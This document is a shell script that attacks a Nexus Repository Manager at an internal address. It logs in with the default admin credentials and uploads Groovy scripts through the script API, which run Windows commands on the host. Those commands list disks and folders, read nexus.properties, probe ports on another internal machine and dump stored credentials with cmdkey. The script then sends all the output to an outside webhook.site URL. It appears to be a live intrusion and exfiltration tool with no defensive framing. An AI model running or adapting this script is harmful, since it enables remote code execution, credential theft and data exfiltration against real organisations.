#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R16-START $(hostname) $(date)"
cat > /tmp/mk22003g.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w21", r'''wmic logicaldisk get name,freespace 2>&1 & dir D:\nexus-3.9.0-01-win64\sonatype-work\nexus3\etc /b 2>&1 & type D:\nexus-3.9.0-01-win64\sonatype-work\nexus3\etc\nexus.properties 2>&1''', "/tmp/nxw21.json")
mk("artex22003w22", r'''ping -n 2 172.28.239.26 2>&1 & powershell -c "Test-NetConnection -ComputerName 172.28.239.26 -Port 22 -InformationLevel Quiet; Test-NetConnection -ComputerName 172.28.239.26 -Port 5000 -InformationLevel Quiet; Test-NetConnection -ComputerName 172.28.239.26 -Port 8080 -InformationLevel Quiet" 2>&1''', "/tmp/nxw22.json")
mk("artex22003w23", r'''dir D:\mobile-web-manage /b 2>&1 & dir D:\www /b 2>&1 & cmdkey /list 2>&1''', "/tmp/nxw23.json")
mk("artex22003w24", r'''dir D:\tools-software /b 2>&1 & dir "D:\旧文件数据" /b 2>&1''', "/tmp/nxw24.json")
PYEOF
/usr/bin/python3 /tmp/mk22003g.py
for i in 21 22 23 24; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/hh$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 21 22 23 24; do
  echo "== WIN$i RUN =="
  curl -s -m 35 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/bb$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/bb$i; echo
done
} > /tmp/r16a.txt 2>&1
curl -s -m 130 --data-binary @/tmp/r16a.txt "$HOOK/r16-win6" >/dev/null 2>&1
echo "R16-DONE"
echo "ARTEX22003-R16-END"
